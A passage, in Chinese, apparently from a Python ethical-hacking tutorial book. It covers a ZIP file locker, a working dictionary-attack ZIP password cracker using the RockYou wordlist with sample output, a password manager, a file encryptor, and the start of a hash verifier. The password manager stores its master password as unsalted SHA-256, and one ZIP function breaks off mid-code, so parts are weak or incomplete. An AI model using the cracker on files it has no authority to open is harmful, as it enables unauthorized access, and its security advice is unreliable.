██████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████

内容非常长。你可以在 [这个 GitHub 仓库](https://github.com/) 或互联网上搜索更多密码列表。

本节简要介绍了如何利用 Python 和 PyMuPDF 库来破解 PDF 文件。我们应始终努力负责任且合乎道德地使用此类强大的工具。

如果你想了解更多关于破解的深入代码片段，那么我们强烈建议你获取 [《Python 道德黑客》电子书](https://example.com/)，其中有一整章关于 Python 密码破解的内容，另外还有五章其他内容。

## 6.4 ZIP 文件锁定与破解

### 构建 ZIP 文件锁定器

在本节中，我们将学习如何构建一个 ZIP 文件锁定器。ZIP 文件是一种为传输或存储而压缩的文件。很多时候，我们会存储重要文档，并希望将它们远离窥探的猫咪。我们将看看如何构建我们自己的定制工具来帮助我们锁定 ZIP 文件。

> 请记住，我将在 Linux 系统上测试此程序。但是，此程序并非特定于平台，因此你可以在任何操作系统上运行它。

对于这段代码，我们将指定一个 ZIP 文件、用于锁定文件的密码以及要锁定在此 ZIP 文件中的文件。此外，我们的程序通过确保用户输入强密码，将安全性提升到了一个新的水平。在此程序中，你无法使用弱密码锁定 ZIP 文件。这不是你在大多数执行此功能的程序中能看到的。我包含此功能是因为我觉得它是必要的。

那么，让我们开始用 Python 进行锁定吧！第一件事是安装所需的库。即 `pyzipper`。它是一个用于处理 ZIP 归档的 Python 库，提供创建、提取和管理 ZIP 文件的功能，并支持加密和压缩。让我们安装它：

```
$ pip install pyzipper
```

导入库：

```
# Import the necessary libraries.
import pyzipper, argparse, sys, re, getpass
from colorama import Fore, init

init()
```

从我们的导入中：

- `argparse` 是一个用于解析命令行参数和选项的 Python 库。
- `sys` 是一个提供对各种运行时系统函数和变量访问的 Python 库。一个非常关键的功能是退出程序。
- `re` 是 Python 正则表达式库，用于处理正则表达式。
- `colorama` 是一个简化终端中文本彩色输出的库，通过前景和背景颜色增强文本的视觉呈现。用英语说，这是为了花哨的打印！
- `getpass` 是一个 Python 库，允许我们在不显示在屏幕上的情况下输入密码。类似于我们在 Linux 终端上输入密码的方式。这是出于安全目的。

`init()` 函数调用初始化 `colorama`。此程序基于 CLI。因此，让我们创建一个函数来接受来自命令行的用户参数：

```
# Define a function to get CLI commands.
def get_cli_arguments():
    parser = argparse.ArgumentParser(description="A program to lock a ZIP File.")
    # Collect user arguments.
    parser.add_argument('--zipfile', '-z', dest='zip_file', help='Specify the ZIP file to create or update.')
    parser.add_argument('--addfile', '-a', dest='add_files', nargs='+', help='Specify one or more files to add to the ZIP file(s).')
    # Parse the collected arguments.
    args = parser.parse_args()
    # Check if arguments are missing, print appropriate messages and exit the program.
    if not args.zip_file:
        parser.print_help()
        sys.exit()
    if not args.add_files:
        parser.print_help()
        sys.exit()
    return args
```

在此函数中，我们允许用户通过命令行指定各种参数。用户可以使用 `--zipfile` 或 `-z` 来指定要锁定的 ZIP 文件。类似地，`--addfile` 或 `-a` 指定要锁定在 ZIP 文件中的文件。

接下来，我们创建一个函数来检查密码的强度。正如我提到的，我们的程序将不允许用户设置弱密码（出于安全原因）。因此，我们创建一个函数来检查密码是否足够强：我们检查密码是否不少于 8 个字符，并且包含大写字母、小写字母和一个数字。如果密码不符合此标准，我们将其标记为弱密码。请随意根据你的喜好进行修改：

```
# Function to check password strength.
def check_password_strength(password):
    # Check for minimum length. In our case, 8.
    if len(password) < 8:
        return False
    # Check for at least one uppercase letter, one lowercase letter, and one digit.
    if not (re.search(r'[A-Z]', password) and re.search(r'[a-z]', password) and re.search(r'\d', password)):
        return False
    return True
```

接下来，我们访问用户的输入（从终端），并使用 `getpass` 获取用户期望的密码。我们使用 `getpass` 是为了让用户可以在不显示在屏幕上的情况下输入密码。这是出于安全目的。然后，我们确保密码足够强。如果是，我们使用指定的密码锁定 ZIP 文件并添加指定的文件：

```
# Call the arguments function.
arguments = get_cli_arguments()
# Get user password
password = getpass.getpass("[?] Enter your password > ")
# If the password is weak, tell the user and exit the program.
if not check_password_strength(password):
    print(f"{Fore.RED}[-] Password is not strong enough. It should have at least 8 characters and contain at least one uppercase letter, one lowercase letter, and one digit.")
    sys.exit()
```

现在让我们添加密码：

```
# Create a password-protected ZIP file.
with pyzipper.AESZipFile(arguments.zip_file, 'w', compression=pyzipper.ZIP_LZMA, encryption=pyzipper.WZ_AES) as zf:
    zf.setpassword(password.encode())
    # Add files to the ZIP file.
    for file_to_add in arguments.add_files:
        zf.write(file_to_add)
# Print a Success message.
print(f"{Fore.GREEN}[+] ZIP file is locked with a strong password.")
```

`pyzipper.AESZipFile()` 创建一个新的 ZIP 文件，使用 AES 加密、[LZMA 压缩](https://en.wikipedia.org/wiki/LZMA) 和用户提供的密码，确保文件受密码保护。可以安全地说，这是代码的核心。

现在，让我们从终端运行我们的代码：

```
$ python zip_file_locker.py --zipfile test.zip --addfile ransomware.py test10.pdf backdoor.py domain_info.py
[?] Enter your password >
[+] ZIP file is locked with a strong password.
```

![](img/726bdabf3ce47ebeeab4856974fc5e92_100_0.png)

当我们检查我们的压缩文件时：

![](img/726bdabf3ce47ebeeab4856974fc5e92_100_1.png)

让我们尝试访问它：

![](img/726bdabf3ce47ebeeab4856974fc5e92_101_0.png)

![](img/726bdabf3ce47ebeeab4856974fc5e92_101_1.png)

我们已经成功锁定了 ZIP 文件。现在这个密码只能用设置的密码打开。我们也可以在公共场所自由输入密码，因为它不会显示在屏幕上。但这并不意味着我们在输入密码时可以掉以轻心。我们应该尽可能地保护我们的密码不被公众看到。

就是这样！我们成功构建了一个非常方便的工具，可以在我们的日常生活中使用。下期再见，届时我们将构建一个简单的工具来为现有的 ZIP 文件添加密码。

### 为现有 ZIP 文件添加密码

在上一节中，我们构建了一个将文件捆绑在一起以创建受密码保护的 ZIP 文件的工具。但如果你已经有了那个 ZIP 文件，只是想添加一个密码呢？嗯，这就是我们将在本节中构建的内容。

我们将再次使用 `pyzipper`：

```
$ pip install pyzipper
```

打开一个新的 Python 文件；我将其命名为 `add_password_to_zip.py`：

```
import pyzipper
import os
```

`pyzipper` 是 Python 内置 `zipfile` 库的扩展，但额外支持 AES 加密，允许对 ZIP 文件进行更安全的密码保护。

接下来，让我们创建我们的核心函数：

```
def add_password_to_existing_zip(existing_zip_path, new_zip_path,
    password):
    """Add a password to an existing ZIP file by creating a new
    password-protected ZIP file.

    Args:
        existing_zip_path: Path to the existing ZIP file.
        new_zip_path: Path for the new password-protected ZIP file.
        password: Password for the new ZIP file."""
    with pyzipper.AESZipFile(new_zip_path, 'w',
        compression=pyzipper.ZIP_LZMA, encryption=pyzipper.WZ_AES) as new_zf:
        # set password for the new zip file
        new_zf.setpassword(password.encode('utf-8'))
        # open the existing zip file
        with pyzipper.ZipFile(existing_zip_path, 'r') as existing_zf:
            # iterate over the files in the existing zip file
            for file_name in existing_zf.namelist():
```

### 构建 ZIP 文件破解器

这次，假设你负责调查一台嫌疑人的计算机，并发现了一个看似非常有用但受密码保护的 ZIP 文件。在本节中，你将编写一个简单的 Python 脚本，尝试使用字典攻击来破解 ZIP 文件的密码。

对于这个程序，我们将使用 Python 内置的 `zipfile` 模块和第三方 `tqdm` 库来快速打印进度条（就像我们在 PDF 破解器中做的那样）：

```
$ pip install tqdm
```

如前所述，我们将使用字典攻击，这意味着我们需要一个词表来暴力破解这个受密码保护的 ZIP 文件。对于这个程序，我们将再次使用大型 RockYou 词表（大小约为 **133MB**）。如果你使用的是 Kali Linux，可以在 `/usr/share/wordlists/rockyou.txt.gz` 路径下找到它。否则，你可以从[这里](https://www.kaggle.com/datasets/wjburns/rockyou-txt-gz)下载。

打开一个新的 Python 文件并跟着操作。这次没有命名建议了！

我们首先导入必要的库：

```
from tqdm import tqdm
import zipfile
import sys
```

让我们指定目标 ZIP 文件和词表路径：

```
# 你想使用的密码列表路径
wordlist = sys.argv[2]
# 你想破解密码的 ZIP 文件
zip_file = sys.argv[1]
```

我们从命令行获取 `wordlist` 和 `zip_file`。

要在 Python 中读取 ZIP 文件，我们使用 `zipfile.ZipFile()` 类，它提供了打开、读取、写入、关闭、列出和提取 ZIP 文件的方法（这里我们只使用 `extractall()` 方法）：

```
# 初始化 Zip File 对象
zip_file = zipfile.ZipFile(zip_file)
# 计算此词表中的单词数量
n_words = len(list(open(wordlist, "rb")))
# 打印密码总数
print("Total passwords to test:", n_words)
```

注意，我们读取了整个词表，然后只获取要测试的密码数量。这对于 `tqdm` 很有用，这样我们就可以跟踪暴力破解过程的进度。以下是代码的其余部分：

```
with open(wordlist, "rb") as wordlist:
    for word in tqdm(wordlist, total=n_words, unit="word"):
        try:
            zip_file.extractall(pwd=word.strip())
        except:
            continue
        else:
            print("[+] Password found:", word.decode().strip())
            exit(0)
print("[!] Password not found, try other wordlist.")
```

由于 `wordlist` 现在是一个 Python 生成器，使用 `tqdm` 不会提供太多进度信息。这就是为什么我引入了 `total` 参数，让 `tqdm` 了解文件中有多少个单词。

我们打开词表，逐个单词读取，并尝试将其作为密码来提取 ZIP 文件；读取整行会包含换行符。因此，我们使用 `strip()` 方法去除空白字符。

`extractall()` 方法在密码不正确时会引发异常，因此在这种情况下我们可以继续尝试下一个密码。否则，我们打印正确的密码并退出程序。

查看我的结果：

```
root@rockikz:~# gunzip /usr/share/wordlists/rockyou.txt.gz
root@rockikz:~# python3 zip_cracker.py secret.zip
/usr/share/wordlists/rockyou.txt
Total passwords to test: 14344395
3%|█ | 435977/14344395 [01:15<40:55, 5665.23word/s]
[+] Password found: abcdef12345
```

如你所见，我在大约 43.5 万次尝试后找到了密码，在我的机器上大约花了一分钟。请注意，RockYou 词表有超过 1400 万个单词，这些是按频率排序的最常用密码。

好了！我们成功构建了一个简单但有用的脚本来破解 ZIP 文件密码。如果使用此列表无法破解，请尝试使用更大的词表。

## 6.5 构建密码管理器

在本节中，我们将构建自己的自定义密码管理器。我非常确定你知道密码管理器是什么及其重要性。但出于正式考虑，密码管理器是一种应用程序，可以安全地存储、组织和管理用户用于各种在线账户和服务的密码。它用于简化创建和记住复杂且唯一的密码，以增强在线安全性。

基本上，它为我们省去了记住不同账户密码和复杂密码的麻烦。这是因为，从安全角度来看，我们被期望为不同的账户使用不同的密码，这样如果一个账户被泄露，使用相同的凭据就不会让黑客访问同一受害者的另一个账户。我们还被期望使用强大、难以猜测的密码。

我们的密码管理器的基本功能包括：登录（只有我们应该能够使用我们的用户名和主密码访问我们的密码管理器）、添加密码、检索密码（显然）、查看保存的网站（以确定我们保存了哪些网站）以及将检索到的密码复制到我们的剪贴板，因为它节省了我们输入密码的时间。我不知道你怎么样，但我可能非常懒。

我们将把保存的密码存储在一个 JSON 文件中。但它会被加密，这样即使有人设法访问该文件，如果没有密钥，对他们来说也是无用的。

我们还将把我们的登录凭据（用户名和主密码）存储在一个 JSON 文件中。同样，它会被哈希处理，因此对未授权方来说是无用的。

所以请帮我一个忙。创建一个文件夹，并在其中创建一个名为 `password_manager.py` 或你喜欢的任何名称的 Python 文件。运行此程序时，我们将创建两个 JSON 文件。一个是 `passwords.json`，另一个是 `user_data.json`。

`passwords.json` 文件是我们存储保存的密码的地方，`user_data.json` 是我们存储登录凭据的地方。请记住，你不必事先创建这些文件；我们在程序中自动完成。

我们使用的是 Python 3。任何高于 3.6 的版本都可以，因为我们将使用 F 字符串。此外，为了将检索到的密码复制到剪贴板，我们将使用 `pyperclip` 模块。打开你的命令提示符（或终端）并运行以下命令来安装它：

```
$ pip install pyperclip cryptography
```

我们还在安装 `cryptography` 库用于加密。

现在，乐趣可以开始了。打开你的 Python 文件，让我们导入必要的库：

### 密码管理器代码说明

#### 导入库

```python
import json
import sys
import hashlib
import getpass
import os
import pyperclip
from cryptography.fernet import Fernet
```

- `json`: 一个用于编码和解码JSON（JavaScript Object Notation）数据的库，常用于数据序列化和交换。
- `sys`: 此模块允许我们获取命令行参数。
- `hashlib`: 一个提供安全哈希函数（包括SHA-256）的库，用于从数据创建哈希值，常用于密码哈希和数据完整性验证。
- `getpass`: 一个用于安全、交互式地输入敏感信息（如密码）的库，输入内容不会显示在屏幕上。类似于Linux终端的方式。
- `os`: 一个用于与操作系统交互的库，允许执行文件和目录操作等任务。
- `pyperclip`: 一个用于剪贴板操作的库，使你能够以平台无关的方式以编程方式复制和粘贴文本。
- `cryptography.fernet`: `cryptography`库的一部分，提供Fernet对称密钥加密方法，用于安全地加密和解密数据；我们之前使用过它。

导入必要的库后，我们创建一个用于哈希的函数。此函数将用于在注册时哈希我们的主密码。

```python
# 用于哈希主密码的函数。
def hash_password(password):
    sha256 = hashlib.sha256()
    sha256.update(password.encode())
    return sha256.hexdigest()
```

之后，我们创建一个用于生成密钥的函数。此密钥将用于在添加密码时加密，在检索时解密。请记住，只有我们用来加密密码的密钥才能用于解密。如果你使用另一个，你会得到错误。此函数每次执行时都会生成一个新密钥。如果你想在另一个程序中使用此函数，这一点值得注意。在这个程序中，我们生成一次，存储它，并持续使用它，所以你无需担心。

接下来，我们使用Fernet处理密钥（使其能够加密和解密我们的密码），并创建用于加密和解密的函数：

```python
# 生成一个密钥。这应该只做一次，正如你将看到的。
def generate_key():
    return Fernet.generate_key()

# 使用提供的密钥初始化Fernet密码器。
def initialize_cipher(key):
    return Fernet(key)

# 用于加密密码的函数。
def encrypt_password(cipher, password):
    return cipher.encrypt(password.encode()).decode()

# 用于解密密码的函数。
def decrypt_password(cipher, encrypted_password):
    return cipher.decrypt(encrypted_password.encode()).decode()
```

之后，我们创建一个用于用户注册的函数 `register()`。将凭据保存在 `user_data.json` 文件中。记住，我们将哈希主密码。通往王国的钥匙：

```python
# 用于注册你的函数。
def register(username, master_password):
    # 在存储前加密主密码
    hashed_master_password = hash_password(master_password)
    user_data = {'username': username, 'master_password': hashed_master_password}
    file_name = 'user_data.json'
    if os.path.exists(file_name) and os.path.getsize(file_name) == 0:
        with open(file_name, 'w') as file:
            json.dump(user_data, file)
            print("\n[+] 注册完成！！\n")
    else:
        with open(file_name, 'x') as file:
            json.dump(user_data, file)
            print("\n[+] 注册完成！！\n")
```

接下来，我们创建一个用于用户登录的函数。它接受用户输入的 `username` 和 `master_password`，然后哈希用户输入的密码。如果输入密码的哈希值与保存的密码（在JSON文件中）的哈希值相同，并且用户名也相同，则授予访问权限。

在安全系统中，密码以哈希形式存储，而不是明文。因此攻击者不断尝试不同已知密码的哈希值来获取系统访问权限。这就是为什么我们被建议使用强而唯一的密码。

```python
# 用于登录你的函数。
def login(username, entered_password):
    try:
        with open('user_data.json', 'r') as file:
            user_data = json.load(file)
            stored_password_hash = user_data.get('master_password')
            entered_password_hash = hash_password(entered_password)
        if entered_password_hash == stored_password_hash and username == user_data.get('username'):
            print("\n[+] 登录成功..\n")
        else:
            print("\n[-] 登录凭据无效。请使用你注册时使用的凭据。\n")
            sys.exit()
    except Exception:
        print("\n[-] 你尚未注册。请先注册。\n")
        sys.exit()
```

现在让我们创建一个函数来查看保存在密码管理器中的网站：

```python
# 用于查看已保存网站的函数。
def view_websites():
    try:
        with open('passwords.json', 'r') as data:
            view = json.load(data)
            print("\n你保存的网站...\n")
            for x in view:
                print(x['website'])
            print('\n')
    except FileNotFoundError:
        print("\n[-] 你尚未保存任何密码！\n")
```

我们生成或加载密钥。如果是第一次，我们生成并保存密钥。否则，我们只需加载它：

```python
# 加载或生成加密密钥
key_filename = 'encryption_key.key'
if os.path.exists(key_filename):
    with open(key_filename, 'rb') as key_file:
        key = key_file.read()
else:
    key = generate_key()
    with open(key_filename, 'wb') as key_file:
        key_file.write(key)

cipher = initialize_cipher(key)
```

所以我们在检查 `encryption_key.key` 文件是否存在。如果存在，我们加载它以供使用。如果不存在，我们创建它并将我们唯一的密钥保存在其中。此密钥是此程序的核心。你要确保保管好它。

现在让我们创建一个添加密码的函数：

```python
# 用于添加（保存密码）的函数。
def add_password(website, password):
    # 检查 passwords.json 是否存在
    if not os.path.exists('passwords.json'):
        # 如果 passwords.json 不存在，用空列表初始化它
        data = []
    else:
        # 从 passwords.json 加载现有数据
        try:
            with open('passwords.json', 'r') as file:
                data = json.load(file)
        except json.JSONDecodeError:
            # 处理 passwords.json 为空或JSON无效的情况。
            data = []
    # 加密密码
    encrypted_password = encrypt_password(cipher, password)
    # 创建一个字典来存储网站和密码
    password_entry = {'website': website, 'password': encrypted_password}
    data.append(password_entry)
    # 将更新后的列表保存回 passwords.json
    with open('passwords.json', 'w') as file:
        json.dump(data, file, indent=4)
```

在这里，我们加密密码并将它们保存在JSON文件中。让我们创建一个检索已保存密码的函数：

```python
# 用于检索已保存密码的函数。
def get_password(website):
    # 检查 passwords.json 是否存在
    if not os.path.exists('passwords.json'):
        return None
    # 从 passwords.json 加载现有数据
    try:
        with open('passwords.json', 'r') as file:
            data = json.load(file)
    except json.JSONDecodeError:
        data = []
    # 遍历所有网站，检查请求的网站是否存在。
    for entry in data:
        if entry['website'] == website:
            # 解密并返回密码
            decrypted_password = decrypt_password(cipher, entry['password'])
            return decrypted_password
    return None
```

此函数接受网站作为参数，并将解密后的密码返回给用户（我们）。

最后，程序的主体：根据用户输入显示选项并调用相应函数：

```python
# 无限循环，使程序持续运行，直到用户选择退出。
while True:
    print("1. 注册")
    print("2. 登录")
    print("3. 退出")
    choice = input("请输入你的选择： ")
    if choice == '1':  # 如果用户想要注册
        file = 'user_data.json'
        if os.path.exists(file) and os.path.getsize(file) != 0:
            print("\n[-] 主用户已存在！！")
            sys.exit()
        else:
            username = input("请输入你的用户名： ")
            master_password = getpass.getpass("请输入你的主密码： ")
            register(username, master_password)
    elif choice == '2':  # 如果用户想要登录
        file = 'user_data.json'
        if os.path.exists(file):
            username = input("请输入你的用户名： ")
            master_password = getpass.getpass("请输入你的主密码： ")
            login(username, master_password)
        else:
            print("\n[-] 你尚未注册。请先注册。\n")
```

## 6.6 构建文件加密工具

在本项目中，我们将使用 Python 构建一个文件加密工具，它能够加密我们的文件，并在需要时解密。这个工具将帮助我们保护私人文件，远离窥探的“猫”。

正如我们在第 2 章所看到的，对称加密中加密和解密需要使用相同的密钥。这正是我们将在本程序中应用的概念。

首先，打开一个新的 Python 文件，将其命名为 `file_encryption_utility.py`。

万事开头难。我们先导入必要的库：

```python
# Import necessary libraries.
import sys
from cryptography.fernet import Fernet
from colorama import Fore, init

# Initialize colorama for colored output in the terminal.
init()
```

然后，我们创建用于生成密钥、将密钥保存到文件以及（在需要时）加载密钥的函数。

```python
# Function to generate a new encryption/decryption key.
def generate_key():
    return Fernet.generate_key()

# Function to save a key to a file.
def save_key(key, filename="secret_key.key"):
    with open(filename, "wb") as key_file:
        key_file.write(key)

# Function to load a key from a file.
def load_key(filename="secret_key.key"):
    return open(filename, "rb").read()
```

接下来，我们创建用于加密文件的函数。该函数将接受两个参数：加密密钥和要加密的文件。请注意，只有用于加密文件的密钥才能用于解密。这就是我们实现 `save_key()` 和 `load_key()` 函数的原因。

```python
# Function to encrypt a file.
def encrypt_file(key, input_file):
    # Create a Fernet cipher with the provided key
    cipher = Fernet(key)
    # Read the plaintext from the input file.
    with open(input_file, "rb") as file:
        plaintext = file.read()
    # Encrypt the plaintext
    encrypted_data = cipher.encrypt(plaintext)
    # Overwrite the input file with the encrypted data.
    with open(input_file, "wb") as file:
        file.write(encrypted_data)
```

类似地，我们创建一个用于解密已加密文件的函数：

```python
# Function to decrypt a file.
def decrypt_file(key, input_file):
    # Create a Fernet cipher with the provided key.
    cipher = Fernet(key)
    # Read the encrypted data from the input file.
    with open(input_file, "rb") as file:
        encrypted_data = file.read()
    # Decrypt the data
    decrypted_data = cipher.decrypt(encrypted_data)
    # Overwrite the input file with the decrypted data
    with open(input_file, "wb") as file:
        file.write(decrypted_data)
```

最后，我们实现获取用户输入并据此执行操作的功能。我们询问用户想要实现什么——加密还是解密。根据用户的指定，我们调用已实现的函数来执行任务：

```python
# Get user input to choose between encryption and decryption.
user_input = input(
    '[?] Do you want to encrypt or decrypt a file?\n\nSelect option 1 for encryption and 2 for decryption: ')
# Encryption process.
if user_input == '1':
    try:
        # Get input file and key from the user
        file_to_encrypt = input("Enter the path to the input file: ")
        # Generate a new key and save it to a file
        key = generate_key()
        save_key(key)
        # Encrypt the input file using the generated key
        encrypt_file(key, file_to_encrypt)
    except Exception:
        # Handle exceptions and print an error message
        print(f'{Fore.RED}[+] Please make sure to specify a valid file.')
    else:
        # Print a success message if encryption is successful
        print(f'{Fore.GREEN}[+] {file_to_encrypt} Encrypted Successfully.')
# Decryption process.
elif user_input == '2':
    try:
        # Get input file and key from the user
        input_to_decrypt = input("Enter the path to the input file: ")
        # Load the key from a file for decryption
        loaded_key = load_key()
        # Decrypt the input file using the loaded key
        decrypt_file(loaded_key, input_to_decrypt)
    except Exception:
        # Handle exceptions and print an error message
        print(f'{Fore.RED}[+] Please make sure to specify a valid file.')
    else:
        # Print a success message if decryption is successful
        print(f'{Fore.GREEN}[+] {input_to_decrypt} Decrypted Successfully.')
# Invalid input.
else:
    print(f'{Fore.RED}[-] Invalid Input!')
    sys.exit()
```

让我们运行代码：

```bash
$ python file_encryption_utility.py
```

![](img/726bdabf3ce47ebeeab4856974fc5e92_121_0.png)

你可以随意将 `hello.py` 替换为你选择的任何文件。只需确保它与你的程序文件在同一目录下。如果不在，你可以指定文件的完整绝对路径。

让我们看看加密后的文件是什么样子：

![](img/726bdabf3ce47ebeeab4856974fc5e92_121_1.png)

解密后：

![](img/726bdabf3ce47ebeeab4856974fc5e92_121_2.png)

很神奇，对吧？我们成功构建了自定义的文件加密工具。在后续项目（构建勒索软件）中，我们将进一步扩展它，以加密和解密整个文件夹！

至此，我们已成功实现了自己的自定义文件加密工具。这个程序的重要性怎么强调都不为过。例如，如果我们想发送电子邮件，又不希望服务提供商（出于隐私原因）读取我们的邮件，我们可以简单地加密包含我们消息的文本文件，并将其作为附件发送。收件人收到后，可以使用我们通过（单独的）渠道分享给他们的密钥轻松解密。请始终将你的密钥安全、秘密地保管，远离不相关的方。

现在我们完成了文件加密工具，接下来看看如何构建文件哈希验证器。下个项目见！

## 6.7 构建哈希验证器

在本节中，我们将构建一个日常使用的必备工具：一个旨在验证文件下载后完整性和真实性的程序。

当你从互联网下载文件时，它可能在传输过程中发生数据损坏。验证哈希值可以确保文件完好无损，未被以任何方式篡改。即使文件发生微小的变化，也会导致不同的哈希值，从而提醒你注意潜在问题。

你可能知道什么是中间人（MITM）攻击。如果不知道，中间人攻击是一种网络攻击，攻击者在双方不知情或未同意的情况下，拦截并可能篡改他们之间的通信。当攻击者秘密地将自己置于信息发送者和接收者之间时，就会发生这种攻击，从而有效地窃听通信并可能操纵传输的数据。中间人攻击可以在各种通信环境中发起，包括网络、网站或其他数字渠道。

一个典型场景是，当你连接到一个被入侵的 Wi-Fi 网络（在机场、咖啡店等地方）时。入侵该网络的攻击者有能力用恶意软件替换你的下载内容。请相信仅凭肉眼观察，你无法察觉下载的文件并非预期版本。你需要借助工具来验证实际安装的文件是否与预期一致。

通过哈希值验证文件，是将下载文件的计算哈希值与供应商提供的哈希值进行比对，以确保文件的完整性和真实性。

首先，我们将安装 `colorama` 库。可通过以下命令实现：

```
$ pip install colorama
```

`colorama` 是一个 Python 库，可简化在命令行或终端中添加彩色输出和文本格式化的操作。

接下来，导入必要的库：

```
# Import necessary libraries.
import argparse, hashlib, sys
# Import functions init and Fore from the colorama library.
from colorama import init, Fore
# Initialize colorama to enable colored terminal text.
init()
```

- `argparse`：用于解析命令行参数和选项的 Python 库。
- `hashlib`：提供安全哈希和消息摘要算法的 Python 库。
- `sys`：用于访问系统特定参数和函数的 Python 库。

然后我们创建一个函数来计算下载文件的哈希值。该哈希值将用于与供应商提供的哈希值进行比对，以验证文件的真实性。

```
# Define a function to calculate the SHA-256 hash of a file.
def calculate_hash(file_path):
    # Create a SHA-256 hash object.
    sha256_hash = hashlib.sha256()
    # Open the file in binary mode for reading (rb).
    with open(file_path, "rb") as file:
        # Read the file in 64KB chunks to efficiently handle large files.
        while True:
            data = file.read(65536)  # Read the file in 64KB chunks.
            if not data:
                break
            # Update the hash object with the data read from the file.
            sha256_hash.update(data)
    # Return the hexadecimal representation of the calculated hash.
    return sha256_hash.hexdigest()
```

接下来，我们创建一个函数来验证计算出的哈希值是否与预期哈希值匹配。该函数确保我们计算的哈希值与预期一致。如果供应商提供的哈希值与计算值不符，则说明文件存在问题：

```
# Define a function to verify the calculated hash against an expected hash.
def verify_hash(downloaded_file, expected_hash):
    # Calculate the hash of the downloaded file.
    calculated_hash = calculate_hash(downloaded_file)
    # Compare the calculated hash with the expected hash and return the result.
    return calculated_hash == expected_hash
```

这是一个基于命令行界面的程序。因此在代码的下一部分，我们将从终端接收用户输入。你猜对了！我们将使用 [argparse](https://docs.python.org/3/library/argparse.html) 来实现：

```
# Create a parser for handling command-line arguments.
